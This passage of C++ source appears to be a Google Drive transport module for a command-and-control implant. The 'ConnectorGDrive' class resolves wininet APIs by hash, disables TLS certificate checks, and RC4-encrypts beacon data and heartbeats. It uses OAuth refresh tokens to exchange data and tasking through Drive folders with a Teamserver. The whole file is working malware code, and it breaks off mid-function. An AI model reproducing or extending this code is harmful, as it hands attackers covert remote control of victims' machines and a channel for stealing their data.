#include "ConnectorGDrive.h"
#include "Agent.h"
#include "ApiLoader.h"
#include "ApiDefines.h"
#include "ProcLoader.h"
#include "TransportUtils.h"
#include "Crypt.h"
#include "utils.h"

#ifndef TRUE
#define TRUE 1
#endif
#ifndef FALSE
#define FALSE 0
#endif
#ifndef NULL
#define NULL 0
#endif

// ==================== File-based Logging Implementation ====================
#define GDRV_LOG_FILENAME "gdrive_debug.log"

// Win32 constants needed by GDriveLogWrite (not in stub windows.h)
#ifndef FILE_APPEND_DATA
#define FILE_APPEND_DATA 0x00000004
#endif
#ifndef FILE_SHARE_READ
#define FILE_SHARE_READ 0x00000001
#endif
#ifndef FILE_SHARE_WRITE
#define FILE_SHARE_WRITE 0x00000002
#endif
#ifndef OPEN_ALWAYS
#define OPEN_ALWAYS 4
#endif
#ifndef FILE_ATTRIBUTE_NORMAL
#define FILE_ATTRIBUTE_NORMAL 0x00000080
#endif

void GDriveLogWrite(const char* level, const char* fmt, ...) {
	HANDLE hFile = ApiWin->CreateFileA(
		GDRV_LOG_FILENAME,
		FILE_APPEND_DATA,
		FILE_SHARE_READ | FILE_SHARE_WRITE,
		NULL,
		OPEN_ALWAYS,
		FILE_ATTRIBUTE_NORMAL,
		NULL
	);
	if (hFile == INVALID_HANDLE_VALUE) return;

	SYSTEMTIME st;
	ApiWin->GetLocalTime(&st);

	CHAR buffer[4096];
	int offset = 0;

	offset = ApiWin->snprintf(buffer, sizeof(buffer),
		"[%04d-%02d-%02d %02d:%02d:%02d.%03d] [GDrive] [%s] ",
		st.wYear, st.wMonth, st.wDay,
		st.wHour, st.wMinute, st.wSecond, st.wMilliseconds,
		level);

	if (offset < (int)sizeof(buffer) - 2) {
		va_list args;
		va_start(args, fmt);
		offset += ApiWin->vsnprintf(buffer + offset, sizeof(buffer) - offset, fmt, args);
		va_end(args);
	}

	if (offset < (int)sizeof(buffer) - 2) {
		buffer[offset++] = '\r';
		buffer[offset++] = '\n';
	}

	DWORD written;
	ApiWin->WriteFile(hFile, buffer, offset, &written, NULL);
	ApiNt->NtClose(hFile);
}

// Helper function to find substring
static CHAR* StrStrA(const CHAR* haystack, const CHAR* needle) {
	if (!haystack || !needle) return NULL;
	ULONG needleLen = StrLenA(needle);
	if (needleLen == 0) return (CHAR*)haystack;

	for (const CHAR* p = haystack; *p; p++) {
		if (*p == needle[0]) {
			BOOL match = TRUE;
			for (ULONG i = 1; i < needleLen; i++) {
				if (p[i] != needle[i]) {
					match = FALSE;
					break;
				}
			}
			if (match) return (CHAR*)p;
		}
	}
	return NULL;
}

// Hex decode: convert hex string to bytes
static BYTE* HexDecode(const CHAR* hex, ULONG* out_len, GDRIVEFUNC* func) {
	if (!hex || !out_len) return NULL;
	ULONG hexLen = StrLenA(hex);
	if (hexLen % 2 != 0) return NULL;
	*out_len = hexLen / 2;
	BYTE* out = (BYTE*)func->LocalAlloc(LPTR, *out_len);
	if (!out) return NULL;
	for (ULONG i = 0; i < *out_len; i++) {
		CHAR hi = hex[i*2];
		CHAR lo = hex[i*2+1];
		auto hexVal = [](CHAR c) -> int {
			if (c >= '0' && c <= '9') return c - '0';
			if (c >= 'a' && c <= 'f') return c - 'a' + 10;
			if (c >= 'A' && c <= 'F') return c - 'A' + 10;
			return -1;
		};
		int h = hexVal(hi), l = hexVal(lo);
		if (h < 0 || l < 0) { func->LocalFree(out); *out_len = 0; return NULL; }
		out[i] = (BYTE)((h << 4) | l);
	}
	return out;
}

// URL-encode a string (for OAuth token request)
static void UrlEncode(const CHAR* src, CHAR* dst, ULONG dstSize)
{
	if (!src || !dst) return;
	ULONG di = 0;
	const CHAR hex[] = "0123456789ABCDEF";
	for (const CHAR* p = src; *p && di < dstSize - 4; p++) {
		CHAR c = *p;
		if ((c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9') ||
			c == '-' || c == '_' || c == '.' || c == '~') {
			dst[di++] = c;
		} else if (c == ' ') {
			dst[di++] = '+';
		} else {
			dst[di++] = '%';
			dst[di++] = hex[((BYTE)c >> 4) & 0xF];
			dst[di++] = hex[(BYTE)c & 0xF];
		}
	}
	dst[di] = 0;
}

// HTTP request helper — returns response buffer and sets statusCode
static BOOL HttpRequest(
	GDRIVEFUNC* func,
	const CHAR* method,
	const CHAR* url,
	const CHAR* extraHeaders,
	const CHAR* body,
	ULONG bodyLen,
	BYTE** outResponse,
	ULONG* outResponseSize,
	DWORD* outStatusCode
) {
	*outResponse = NULL;
	*outResponseSize = 0;
	if (outStatusCode) *outStatusCode = 0;

	GDRV_DEBUG("HttpRequest: %s %s (body=%d bytes)", method, url, bodyLen);

	// Parse URL
	CHAR host[256] = {0};
	CHAR path[2048] = {0};
	BOOL isHttps = FALSE;

	const CHAR* urlPtr = url;
	if (StrStrA(url, "https://")) {
		isHttps = TRUE;
		urlPtr += 8;
	} else if (StrStrA(url, "http://")) {
		urlPtr += 7;
	}

	const CHAR* slashPos = StrChrA((CHAR*)urlPtr, '/');
	if (slashPos) {
		ULONG hostLen = (ULONG)(slashPos - urlPtr);
		if (hostLen > 255) hostLen = 255;
		memcpy(host, urlPtr, hostLen);
		host[hostLen] = 0;

		ULONG pathLen = StrLenA(slashPos);
		if (pathLen > 2047) pathLen = 2047;
		memcpy(path, slashPos, pathLen);
		path[pathLen] = 0;
	} else {
		ULONG hostLen = StrLenA(urlPtr);
		if (hostLen > 255) hostLen = 255;
		memcpy(host, urlPtr, hostLen);
		host[hostLen] = 0;
		path[0] = '/';
		path[1] = 0;
	}

	GDRV_DEBUG("HttpRequest: parsed host=%s, path=%s, https=%d", host, path, isHttps);

	HINTERNET hInternet = func->InternetOpenA("Mozilla/5.0", INTERNET_OPEN_TYPE_PRECONFIG, NULL, NULL, 0);
	if (!hInternet) {
		GDRV_ERROR("HttpRequest: InternetOpenA failed (LE=%d)", func->GetLastError());
		return FALSE;
	}

	HINTERNET hConnect = func->InternetConnectA(hInternet, host, isHttps ? 443 : 80, NULL, NULL, INTERNET_SERVICE_HTTP, 0, 0);
	if (!hConnect) {
		GDRV_ERROR("HttpRequest: InternetConnectA to %s failed (LE=%d)", host, func->GetLastError());
		func->InternetCloseHandle(hInternet);
		return FALSE;
	}

	CHAR acceptTypes[] = {'*', '/', '*', 0};
	LPCSTR rgpszAcceptTypes[] = {acceptTypes, 0};
	DWORD flags = INTERNET_FLAG_RELOAD | INTERNET_FLAG_NO_CACHE_WRITE | INTERNET_FLAG_NO_COOKIES;
	if (isHttps) flags |= INTERNET_FLAG_SECURE;

	HINTERNET hRequest = func->HttpOpenRequestA(hConnect, method, path, NULL, NULL, rgpszAcceptTypes, flags, 0);
	if (!hRequest) {
		GDRV_ERROR("HttpRequest: HttpOpenRequestA failed (LE=%d)", func->GetLastError());
		func->InternetCloseHandle(hConnect);
		func->InternetCloseHandle(hInternet);
		return FALSE;
	}

	// SSL options for HTTPS
	if (isHttps) {
		DWORD dwFlags = 0;
		DWORD dwBuffer = sizeof(DWORD);
		func->InternetQueryOptionA(hRequest, INTERNET_OPTION_SECURITY_FLAGS, &dwFlags, &dwBuffer);
		dwFlags |= SECURITY_FLAG_IGNORE_UNKNOWN_CA | SECURITY_FLAG_IGNORE_CERT_CN_INVALID |
		           SECURITY_FLAG_IGNORE_CERT_DATE_INVALID | SECURITY_FLAG_IGNORE_REVOCATION;
		func->InternetSetOptionA(hRequest, INTERNET_OPTION_SECURITY_FLAGS, &dwFlags, sizeof(dwFlags));
	}

	// Copy extra headers (callers build auth + content-type)
	CHAR finalHeaders[4096];
	ULONG finalHeadersLen = 0;

	if (extraHeaders && StrLenA(extraHeaders) > 0) {
		ULONG ehLen = StrLenA(extraHeaders);
		if (ehLen < sizeof(finalHeaders)) {
			memcpy(finalHeaders, extraHeaders, ehLen);
			finalHeadersLen = ehLen;
		}
	}
	finalHeaders[finalHeadersLen] = 0;

	GDRV_DEBUG("HttpRequest: sending request (headers=%d bytes)...", finalHeadersLen);
	BOOL sent = func->HttpSendRequestA(hRequest, finalHeaders, finalHeadersLen, (LPVOID)body, bodyLen);
	if (!sent) {
		GDRV_ERROR("HttpRequest: HttpSendRequestA failed (LE=%d)", func->GetLastError());
		func->InternetCloseHandle(hRequest);
		func->InternetCloseHandle(hConnect);
		func->InternetCloseHandle(hInternet);
		return FALSE;
	}

	// Check HTTP status code
	DWORD statusCode = 0;
	DWORD statusCodeSize = sizeof(statusCode);
	if (func->HttpQueryInfoA(hRequest, HTTP_QUERY_STATUS_CODE | HTTP_QUERY_FLAG_NUMBER, &statusCode, &statusCodeSize, NULL)) {
		GDRV_DEBUG("HttpRequest: HTTP status code=%d", statusCode);
	}

	// Read response. Prefer a single exact allocation from Content-Length.
	// If the header is unavailable, grow geometrically instead of reallocating
	// and copying the whole response after every 4 KiB read.
	ULONG totalRead = 0;
	ULONG capacity = 0;
	BYTE* buffer = NULL;
	BOOL readOk = TRUE;
	DWORD contentLength = 0;
	DWORD contentLengthSize = sizeof(contentLength);
	BOOL hasContentLength = func->HttpQueryInfoA(
		hRequest,
		HTTP_QUERY_CONTENT_LENGTH | HTTP_QUERY_FLAG_NUMBER,
		&contentLength,
		&contentLengthSize,
		NULL);

	if (hasContentLength && contentLength > 0) {
		if (contentLength >= 0x7fffffff) {
			GDRV_ERROR("HttpRequest: response too large (%u bytes)", contentLength);
			readOk = FALSE;
		} else {
			capacity = contentLength;
			buffer = (BYTE*)func->LocalAlloc(0, (SIZE_T)capacity + 1);
			if (!buffer) {
				GDRV_ERROR("HttpRequest: LocalAlloc failed for %u bytes", capacity + 1);
				readOk = FALSE;
			}
		}
	} else if (!hasContentLength) {
		capacity = 64 * 1024;
		buffer = (BYTE*)func->LocalAlloc(0, (SIZE_T)capacity + 1);
		if (!buffer) {
			GDRV_ERROR("HttpRequest: fallback LocalAlloc failed for %u bytes", capacity + 1);
			readOk = FALSE;
		}
	}

	while (readOk && (!hasContentLength || totalRead < contentLength)) {
		if (totalRead == capacity) {
			ULONG newCapacity = capacity ? capacity * 2 : 64 * 1024;
			if (newCapacity <= capacity || newCapacity >= 0x7fffffff) {
				GDRV_ERROR("HttpRequest: response exceeds supported size");
				readOk = FALSE;
				break;
			}

			BYTE* newBuffer = (BYTE*)func->LocalAlloc(0, (SIZE_T)newCapacity + 1);
			if (!newBuffer) {
				GDRV_ERROR("HttpRequest: fallback growth failed for %u bytes", newCapacity + 1);
				readOk = FALSE;
				break;
			}
			if (buffer && totalRead > 0)
				memcpy(newBuffer, buffer, totalRead);
			if (buffer)
				func->LocalFree(buffer);
			buffer = newBuffer;
			capacity = newCapacity;
		}

		DWORD requestSize = capacity - totalRead;
		if (requestSize > 64 * 1024)
			requestSize = 64 * 1024;

		DWORD bytesRead = 0;
		if (!func->InternetReadFile(hRequest, buffer + totalRead, requestSize, &bytesRead)) {
			DWORD err = func->GetLastError();
			GDRV_ERROR("HttpRequest: InternetReadFile failed (LE=%d)", err);
			readOk = FALSE;
			break;
		}
		if (bytesRead == 0)
			break;

		totalRead += bytesRead;
	}

	if (readOk && hasContentLength && totalRead != contentLength) {
		GDRV_ERROR("HttpRequest: truncated response (%u/%u bytes)", totalRead, contentLength);
		readOk = FALSE;
	}
	if (buffer)
		buffer[totalRead] = 0;

	func->InternetCloseHandle(hRequest);
	func->InternetCloseHandle(hConnect);
	func->InternetCloseHandle(hInternet);

	GDRV_DEBUG("HttpRequest: response received: %d bytes (status=%d)", totalRead, statusCode);

	if (outStatusCode) *outStatusCode = statusCode;

	if (!readOk) {
		if (buffer)
			func->LocalFree(buffer);
		return FALSE;
	}

	BOOL statusOk = (statusCode >= 200 && statusCode < 300);
	if (!statusOk) {
		if (buffer && totalRead > 0) {
			BYTE* nullBuf = (BYTE*)func->LocalAlloc(0, totalRead + 1);
			if (nullBuf) {
				memcpy(nullBuf, buffer, totalRead);
				nullBuf[totalRead] = 0;
				GDRV_ERROR("HttpRequest: non-2xx response body=[%s]", (CHAR*)nullBuf);
				func->LocalFree(nullBuf);
			}
			func->LocalFree(buffer);
		}
		*outResponse = NULL;
		*outResponseSize = 0;
		return FALSE;
	}

	*outResponse = buffer;
	*outResponseSize = totalRead;

	return (totalRead > 0 || statusCode == 204 || StrCmpA(method, "DELETE") == 0);
}

static ULONGLONG ParseDecimalU64(const CHAR* text)
{
	ULONGLONG value = 0;
	if (!text) return 0;
	while (*text && (*text < '0' || *text > '9')) text++;
	while (*text >= '0' && *text <= '9') {
		value = value * 10 + (ULONGLONG)(*text - '0');
		text++;
	}
	return value;
}

static ULONGLONG ParseRangeNextOffset(const CHAR* rangeHeader)
{
	if (!rangeHeader) return 0;
	const CHAR* dash = StrChrA((CHAR*)rangeHeader, '-');
	if (!dash) return 0;
	ULONGLONG lastByte = ParseDecimalU64(dash + 1);
	return lastByte + 1;
}

static CHAR* QueryHttpHeaderAlloc(GDRIVEFUNC* func, HINTERNET hRequest, const CHAR* headerName)
{
	if (!func || !hRequest || !headerName) return NULL;

	CHAR buffer[4096];
	memset(buffer, 0, sizeof(buffer));
	ULONG nameLen = StrLenA(headerName);
	if (nameLen >= sizeof(buffer)) return NULL;
	memcpy(buffer, headerName, nameLen + 1);

	DWORD bufferSize = sizeof(buffer);
	DWORD index = 0;
	if (!func->HttpQueryInfoA(hRequest, HTTP_QUERY_CUSTOM, buffer, &bufferSize, &index))
		return NULL;

	CHAR* value = (CHAR*)func->LocalAlloc(LPTR, bufferSize + 1);
	if (!value) return NULL;
	memcpy(value, buffer, bufferSize);
	value[bufferSize] = 0;
	return value;
}

static BOOL HttpRequestCaptureHeader(
	GDRIVEFUNC* func,
	const CHAR* method,
	const CHAR* url,
	const CHAR* extraHeaders,
	const CHAR* body,
	ULONG bodyLen,
	const CHAR* captureHeader,
	CHAR** outHeaderValue,
	BYTE** outResponse,
	ULONG* outResponseSize,
	DWORD* outStatusCode,
	BOOL accept308
) {
	if (outHeaderValue) *outHeaderValue = NULL;
	*outResponse = NULL;
	*outResponseSize = 0;
	if (outStatusCode) *outStatusCode = 0;

	CHAR host[256] = {0};
	CHAR path[2048] = {0};
	BOOL isHttps = FALSE;

	const CHAR* urlPtr = url;
	if (StrStrA(url, "https://")) {
		isHttps = TRUE;
		urlPtr += 8;
	} else if (StrStrA(url, "http://")) {
		urlPtr += 7;
	}

	const CHAR* slashPos = StrChrA((CHAR*)urlPtr, '/');
	if (slashPos) {
		ULONG hostLen = (ULONG)(slashPos - urlPtr);
		if (hostLen > 255) hostLen = 255;
		memcpy(host, urlPtr, hostLen);
		host[hostLen] = 0;

		ULONG pathLen = StrLenA(slashPos);
		if (pathLen > 2047) pathLen = 2047;
		memcpy(path, slashPos, pathLen);
		path[pathLen] = 0;
	} else {
		ULONG hostLen = StrLenA(urlPtr);
		if (hostLen > 255) hostLen = 255;
		memcpy(host, urlPtr, hostLen);
		host[hostLen] = 0;
		path[0] = '/';
		path[1] = 0;
	}

	HINTERNET hInternet = func->InternetOpenA("Mozilla/5.0", INTERNET_OPEN_TYPE_PRECONFIG, NULL, NULL, 0);
	if (!hInternet) return FALSE;

	HINTERNET hConnect = func->InternetConnectA(hInternet, host, isHttps ? 443 : 80, NULL, NULL, INTERNET_SERVICE_HTTP, 0, 0);
	if (!hConnect) {
		func->InternetCloseHandle(hInternet);
		return FALSE;
	}

	CHAR acceptTypes[] = {'*', '/', '*', 0};
	LPCSTR rgpszAcceptTypes[] = {acceptTypes, 0};
	DWORD flags = INTERNET_FLAG_RELOAD | INTERNET_FLAG_NO_CACHE_WRITE | INTERNET_FLAG_NO_COOKIES;
	if (isHttps) flags |= INTERNET_FLAG_SECURE;

	HINTERNET hRequest = func->HttpOpenRequestA(hConnect, method, path, NULL, NULL, rgpszAcceptTypes, flags, 0);
	if (!hRequest) {
		func->InternetCloseHandle(hConnect);
		func->InternetCloseHandle(hInternet);
		return FALSE;
	}

	if (isHttps) {
		DWORD dwFlags = 0;
		DWORD dwBuffer = sizeof(DWORD);
		func->InternetQueryOptionA(hRequest, INTERNET_OPTION_SECURITY_FLAGS, &dwFlags, &dwBuffer);
		dwFlags |= SECURITY_FLAG_IGNORE_UNKNOWN_CA | SECURITY_FLAG_IGNORE_CERT_CN_INVALID |
		           SECURITY_FLAG_IGNORE_CERT_DATE_INVALID | SECURITY_FLAG_IGNORE_REVOCATION;
		func->InternetSetOptionA(hRequest, INTERNET_OPTION_SECURITY_FLAGS, &dwFlags, sizeof(dwFlags));
	}

	CHAR finalHeaders[4096];
	ULONG finalHeadersLen = 0;
	if (extraHeaders && StrLenA(extraHeaders) > 0) {
		ULONG ehLen = StrLenA(extraHeaders);
		if (ehLen < sizeof(finalHeaders)) {
			memcpy(finalHeaders, extraHeaders, ehLen);
			finalHeadersLen = ehLen;
		}
	}
	finalHeaders[finalHeadersLen] = 0;

	BOOL sent = func->HttpSendRequestA(hRequest, finalHeaders, finalHeadersLen, (LPVOID)body, bodyLen);
	if (!sent) {
		func->InternetCloseHandle(hRequest);
		func->InternetCloseHandle(hConnect);
		func->InternetCloseHandle(hInternet);
		return FALSE;
	}

	DWORD statusCode = 0;
	DWORD statusCodeSize = sizeof(statusCode);
	func->HttpQueryInfoA(hRequest, HTTP_QUERY_STATUS_CODE | HTTP_QUERY_FLAG_NUMBER, &statusCode, &statusCodeSize, NULL);
	if (outStatusCode) *outStatusCode = statusCode;

	if (captureHeader && outHeaderValue)
		*outHeaderValue = QueryHttpHeaderAlloc(func, hRequest, captureHeader);

	ULONG totalRead = 0;
	BYTE* buffer = NULL;
	while (TRUE) {
		DWORD bytesRead = 0;
		CHAR tempBuf[4096];
		if (!func->InternetReadFile(hRequest, tempBuf, sizeof(tempBuf), &bytesRead))
			break;
		if (bytesRead == 0)
			break;

		BYTE* newBuf = (BYTE*)func->LocalAlloc(0, totalRead + bytesRead);
		if (!newBuf)
			break;
		if (buffer && totalRead > 0) {
			memcpy(newBuf, buffer, totalRead);
			func->LocalFree(buffer);
		}
		buffer = newBuf;
		memcpy(buffer + totalRead, tempBuf, bytesRead);
		totalRead += bytesRead;
	}

	func->InternetCloseHandle(hRequest);
	func->InternetCloseHandle(hConnect);
	func->InternetCloseHandle(hInternet);

	BOOL statusOk = (statusCode >= 200 && statusCode < 300) || (accept308 && statusCode == 308);
	if (!statusOk) {
		if (buffer) func->LocalFree(buffer);
		*outResponse = NULL;
		*outResponseSize = 0;
		return FALSE;
	}

	*outResponse = buffer;
	*outResponseSize = totalRead;
	return TRUE;
}

static void SetUploadError(CHAR* error, size_t errorSize, const CHAR* message)
{
	if (!error || errorSize == 0) return;
	if (!message) message = "";
	ULONG len = StrLenA(message);
	if (len >= errorSize) len = (ULONG)errorSize - 1;
	memcpy(error, message, len);
	error[len] = 0;
}

// ==================== Constructor / Destructor ====================

ConnectorGDrive::ConnectorGDrive()
{
	this->func = (GDRIVEFUNC*)ApiWin->LocalAlloc(LPTR, sizeof(GDRIVEFUNC));
	this->connected = FALSE;
	this->agent_id = NULL;
	this->agent_folder_id = NULL;
	this->uplink_folder_id = NULL;
	this->downlink_folder_id = NULL;
	this->server_hello_id = NULL;
	this->access_token = NULL;
	this->recv_buffer = NULL;
	this->recv_size_val = 0;
	this->beat_data = NULL;
	this->last_processed_id_hash = 0;
	this->token_refresh_at_tick = 0;
	this->consecutive_failures = 0;
	this->last_recv_poll_ok = FALSE;
	this->chunk_msg_id = NULL;
	this->chunk_total = 0;
	this->chunk_count = 0;
	this->chunk_received = NULL;
	this->chunk_part_sizes = NULL;
	this->chunk_file_ids = NULL;
	this->chunk_temp_file = INVALID_HANDLE_VALUE;
	this->chunk_temp_path[0] = 0;

	if (!this->func) {
		GDRV_ERROR("ConnectorGDrive: failed to allocate function table");
		return;
	}

	memset(this->func, 0, sizeof(GDRIVEFUNC));
	this->func->LocalAlloc = ApiWin->LocalAlloc;
	this->func->LocalReAlloc = ApiWin->LocalReAlloc;
	this->func->LocalFree = ApiWin->LocalFree;
	this->func->LoadLibraryA = ApiWin->LoadLibraryA;
	this->func->GetProcAddress = ApiWin->GetProcAddress;
	this->func->GetLastError = ApiWin->GetLastError;

	HMODULE hWininetModule = this->func->LoadLibraryA("wininet.dll");
	if (hWininetModule) {
		this->func->InternetOpenA = (decltype(InternetOpenA)*)GetSymbolAddress(hWininetModule, HASH_FUNC_INTERNETOPENA);
		this->func->InternetConnectA = (decltype(InternetConnectA)*)GetSymbolAddress(hWininetModule, HASH_FUNC_INTERNETCONNECTA);
		this->func->HttpOpenRequestA = (decltype(HttpOpenRequestA)*)GetSymbolAddress(hWininetModule, HASH_FUNC_HTTPOPENREQUESTA);
		this->func->HttpSendRequestA = (decltype(HttpSendRequestA)*)GetSymbolAddress(hWininetModule, HASH_FUNC_HTTPSENDREQUESTA);
		this->func->InternetSetOptionA = (decltype(InternetSetOptionA)*)GetSymbolAddress(hWininetModule, HASH_FUNC_INTERNETSETOPTIONA);
		this->func->InternetQueryOptionA = (decltype(InternetQueryOptionA)*)GetSymbolAddress(hWininetModule, HASH_FUNC_INTERNETQUERYOPTIONA);
		this->func->HttpQueryInfoA = (decltype(HttpQueryInfoA)*)GetSymbolAddress(hWininetModule, HASH_FUNC_HTTPQUERYINFOA);
		this->func->InternetReadFile = (decltype(InternetReadFile)*)GetSymbolAddress(hWininetModule, HASH_FUNC_INTERNETREADFILE);
		this->func->InternetCloseHandle = (decltype(InternetCloseHandle)*)GetSymbolAddress(hWininetModule, HASH_FUNC_INTERNETCLOSEHANDLE);
		this->func->InternetQueryDataAvailable = NULL;
	}
	this->func->SetFilePointerEx = (decltype(SetFilePointerEx)*)GetSymbolAddress(
		SysModules->Kernel32, HASH_FUNC_SETFILEPOINTEREX);

	GDRV_INFO("ConnectorGDrive: default constructor called, func=%p", this->func);
}

ConnectorGDrive::~ConnectorGDrive()
{
	GDRV_INFO("ConnectorGDrive: destructor called, agent_id=%s",
		this->agent_id ? this->agent_id : "(null)");

	if (this->agent_id) func->LocalFree(this->agent_id);
	if (this->agent_folder_id) func->LocalFree(this->agent_folder_id);
	if (this->uplink_folder_id) func->LocalFree(this->uplink_folder_id);
	if (this->downlink_folder_id) func->LocalFree(this->downlink_folder_id);
	if (this->server_hello_id) func->LocalFree(this->server_hello_id);
	if (this->access_token) func->LocalFree(this->access_token);
	if (this->encrypt_key) func->LocalFree(this->encrypt_key);
	if (this->recv_buffer) func->LocalFree(this->recv_buffer);
	if (this->beat_data) func->LocalFree(this->beat_data);
	ResetChunkState();

	GDRV_INFO("ConnectorGDrive: destructor complete");
}

// ==================== SetProfile ====================

BOOL ConnectorGDrive::SetProfile(void* profile, BYTE* beat, ULONG beatSize)
{
	GDRV_INFO("SetProfile: called with beat=%d bytes", beatSize);

	// CRITICAL: GDrive is a new protocol — AgentConfig.h has no BEACON_GDRIVE branch.
	// The framework passes ProfileGeneric{size, data} where data is the JSON profile.
	// We must parse JSON, NOT cast to a dedicated struct.
	typedef struct {
		ULONG size;
		BYTE* data;
	} ProfileGenericGDrive;
	ProfileGenericGDrive* prof = (ProfileGenericGDrive*)profile;
	CHAR* json = (CHAR*)prof->data;

	GDRV_DEBUG("SetProfile: profile size=%d, json.len=%d", prof->size, prof->size);

	// Parse JSON fields from ProfileGeneric
	CHAR* rt = TransportJsonExtractString(json, "refresh_token", func->LocalAlloc);
	CHAR* cid = TransportJsonExtractString(json, "client_id", func->LocalAlloc);
	CHAR* cs = TransportJsonExtractString(json, "client_secret", func->LocalAlloc);
	CHAR* fid = TransportJsonExtractString(json, "folder_id", func->LocalAlloc);

	if (!rt || StrLenA(rt) == 0) {
		GDRV_ERROR("SetProfile: refresh_token is missing or empty");
		if (rt) func->LocalFree(rt);
		if (cid) func->LocalFree(cid);
		if (cs) func->LocalFree(cs);
		if (fid) func->LocalFree(fid);
		return FALSE;
	}
	if (!cid || StrLenA(cid) == 0) {
		GDRV_ERROR("SetProfile: client_id is missing or empty");
		if (rt) func->LocalFree(rt);
		if (cid) func->LocalFree(cid);
		if (cs) func->LocalFree(cs);
		if (fid) func->LocalFree(fid);
		return FALSE;
	}
	if (!cs || StrLenA(cs) == 0) {
		GDRV_ERROR("SetProfile: client_secret is missing or empty");
		if (rt) func->LocalFree(rt);
		if (cid) func->LocalFree(cid);
		if (cs) func->LocalFree(cs);
		if (fid) func->LocalFree(fid);
		return FALSE;
	}

	this->refresh_token = rt;
	this->client_id = cid;
	this->client_secret = cs;
	this->folder_id = fid; // May be NULL if listener hasn't started yet

	// Parse poll_interval_sec
	{
		CHAR* val = TransportJsonExtractString(json, "poll_interval_sec", func->LocalAlloc);
		if (val) {
			this->poll_interval = (ULONG)atoi(val);
			func->LocalFree(val);
		}
		if (this->poll_interval < 1) this->poll_interval = 3;
	}

	// Parse chunk_size_kib
	{
		CHAR* val = TransportJsonExtractString(json, "chunk_size_kib", func->LocalAlloc);
		if (val) {
			this->chunk_size_kib = (ULONG)atoi(val);
			func->LocalFree(val);
		}
		if (this->chunk_size_kib < 64) this->chunk_size_kib = 10 * 1024;
		if (this->chunk_size_kib > 10 * 1024) this->chunk_size_kib = 10 * 1024;
	}

	// Parse recv_timeout_sec
	{
		CHAR* val = TransportJsonExtractString(json, "recv_timeout_sec", func->LocalAlloc);
		if (val) {
			this->recv_timeout = (ULONG)atoi(val);
			func->LocalFree(val);
		}
		if (this->recv_timeout < 30) this->recv_timeout = 180;
	}

		// Parse encrypt_key
		{
			CHAR* val = TransportJsonExtractString(json, "encrypt_key", func->LocalAlloc);
			if (val && StrLenA(val) == 32) {
				this->encrypt_key = val;
			} else {
				if (val) func->LocalFree(val);
			}
		}

	GDRV_INFO("SetProfile: config parsed - clientID=%s..., folder=%s, poll=%ds, chunk=%dKiB, recvTimeout=%ds, encrypt_key=%s",
		this->client_id ? this->client_id : "(null)",
		this->folder_id ? this->folder_id : "(null)",
		this->poll_interval, this->chunk_size_kib, this->recv_timeout,
		this->encrypt_key ? "present" : "missing");

	// Save beat data
	this->beat_data_size = beatSize;
	this->beat_data = (BYTE*)func->LocalAlloc(LMEM_FIXED, beatSize);
	if (this->beat_data)
		memcpy(this->beat_data, beat, beatSize);

	GDRV_INFO("SetProfile: complete (beat data saved)");
	return TRUE;
}

// ==================== WaitForConnection / IsConnected / Disconnect ====================

BOOL ConnectorGDrive::WaitForConnection()
{
	GDRV_INFO("WaitForConnection: called, connected=%d", this->connected);

	if (this->connected) {
		GDRV_INFO("WaitForConnection: already connected, returning TRUE");
		return TRUE;
	}

	if (!RefreshAccessToken()) {
		GDRV_ERROR("WaitForConnection: RefreshAccessToken failed");
		return FALSE;
	}

	if (!DoHandshake()) {
		GDRV_ERROR("WaitForConnection: DoHandshake failed");
		return FALSE;
	}

	this->consecutive_failures = 0;
	this->connected = TRUE;
	GDRV_INFO("WaitForConnection: CONNECTED successfully! agent_id=%s", this->agent_id);
	return TRUE;
}

BOOL ConnectorGDrive::IsConnected()
{
	return this->connected;
}

void ConnectorGDrive::Disconnect()
{
	GDRV_INFO("Disconnect: called, connected=%d, agent_id=%s", this->connected,
		this->agent_id ? this->agent_id : "(null)");

	// Agent/uplink/downlink folders are persistent connection state. The
	// listener removes the whole agent folder only when the agent is deleted
	// from the Teamserver.
	this->connected = FALSE;
	GDRV_INFO("Disconnect: complete");
}

// ==================== Exchange / RecvData / RecvSize / RecvClear ====================

void ConnectorGDrive::Exchange(BYTE* plainData, ULONG plainSize, BYTE* sessionKey)
{
	GDRV_DEBUG("Exchange: called with plainData=%d bytes, sessionKey=%p", plainSize, sessionKey);

	if (!EnsureAccessTokenFresh()) {
		GDRV_ERROR("Exchange: proactive access token refresh failed");
		UpdateTransportHealth(FALSE, "token_refresh");
		return;
	}

	BOOL sendOk = FALSE;
	if (plainSize > 0) {
		GDRV_DEBUG("Exchange: encrypting and sending %d bytes...", plainSize);
		EncryptRC4(plainData, plainSize, sessionKey, 16);
		sendOk = SendData(plainData, plainSize);
		if (!sendOk) {
			GDRV_ERROR("Exchange: SendData FAILED for %d bytes", plainSize);
		} else {
			GDRV_DEBUG("Exchange: send complete");
		}
	}
	else {
		GDRV_DEBUG("Exchange: sending empty heartbeat...");
		sendOk = SendData(NULL, 0);
		if (!sendOk) {
			GDRV_ERROR("Exchange: empty heartbeat SendData FAILED");
		} else {
			GDRV_DEBUG("Exchange: empty heartbeat sent");
		}
	}

	GDRV_DEBUG("Exchange: receiving data...");
	this->last_recv_poll_ok = FALSE;
	RecvDataInternal();
	UpdateTransportHealth(sendOk && this->last_recv_poll_ok, "exchange");
	if (this->recv_size_val > 0 && this->recv_buffer) {
		GDRV_DEBUG("Exchange: decrypting received %d bytes...", this->recv_size_val);
		DecryptRC4(this->recv_buffer, this->recv_size_val, sessionKey, 16);
	}
	GDRV_DEBUG("Exchange: recv complete, recv_size=%d", this->recv_size_val);
}

BYTE* ConnectorGDrive::RecvData()
{
	return this->recv_buffer;
}

int ConnectorGDrive::RecvSize()
{
	return this->recv_size_val;
}

void ConnectorGDrive::RecvClear()
{
	GDRV_DEBUG("RecvClear: clearing buffer (%d bytes)", this->recv_size_val);

	if (this->recv_buffer)
	{
		func->LocalFree(this->recv_buffer);
		this->recv_buffer = NULL;
	}
	this->recv_size_val = 0;
}

void ConnectorGDrive::Sleep(HANDLE wakeupEvent, ULONG workingSleep, ULONG sleepDelay, ULONG jitter, BOOL hasOutput)
{
	ULONG actualSleep = this->poll_interval * 1000;

	if (wakeupEvent)
		WaitForSingleObject(wakeupEvent, actualSleep);
	else
		::Sleep(actualSleep);
}

void ConnectorGDrive::CloseConnector()
{
	GDRV_INFO("CloseConnector: called");
	Disconnect();
	GDRV_INFO("CloseConnector: complete");
}

void ConnectorGDrive::ResetChunkState()
{
	if (this->chunk_temp_file != INVALID_HANDLE_VALUE) {
		ApiNt->NtClose(this->chunk_temp_file);
